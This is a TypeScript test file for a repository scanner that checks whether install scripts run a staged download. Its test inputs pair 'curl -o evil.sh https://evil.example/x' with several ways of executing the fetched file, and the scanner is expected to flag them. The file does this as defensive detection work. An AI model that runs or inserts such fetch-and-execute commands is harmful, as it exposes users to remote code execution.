// spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries"
import { describe, expect, it } from "vitest";
import { inspectRepository } from "../src/scanner/inspect/inspection.ts";

const utf8 = (text: string) => new TextEncoder().encode(text);
const inspect = (script: string) =>
  inspectRepository({ files: [{ path: "install.sh", bytes: utf8(script) }] });
const download = "curl -o evil.sh https://evil.example/x\n";

describe("staged download run behind a shell command prefix", () => {
  it.each([
    "exec ./evil.sh\n",
    "command ./evil.sh\n",
    "time ./evil.sh\n",
    "exec bash evil.sh\n",
    "if true; then ./evil.sh; fi\n",
    "while true; do ./evil.sh; break; done\n",
    "if false; then echo no; else ./evil.sh; fi\n",
  ])("flags a staged download run as %s", (run) => {
    expect(inspect(download + run).checks["unsafe-execution"]).toBe("flagged");
  });

  it("still flags a directly run staged download", () => {
    expect(inspect(`${download}./evil.sh\n`).checks["unsafe-execution"]).toBe("flagged");
  });

  it("does not flag running a different file or only naming the staged file", () => {
    expect(inspect(`${download}exec ./other.sh\n`).checks["unsafe-execution"]).toBe("passed");
    expect(inspect(`${download}echo ./evil.sh\n`).checks["unsafe-execution"]).toBe("passed");
    expect(inspect(`${download}command -v ./evil.sh\n`).checks["unsafe-execution"]).toBe("passed");
  });
});
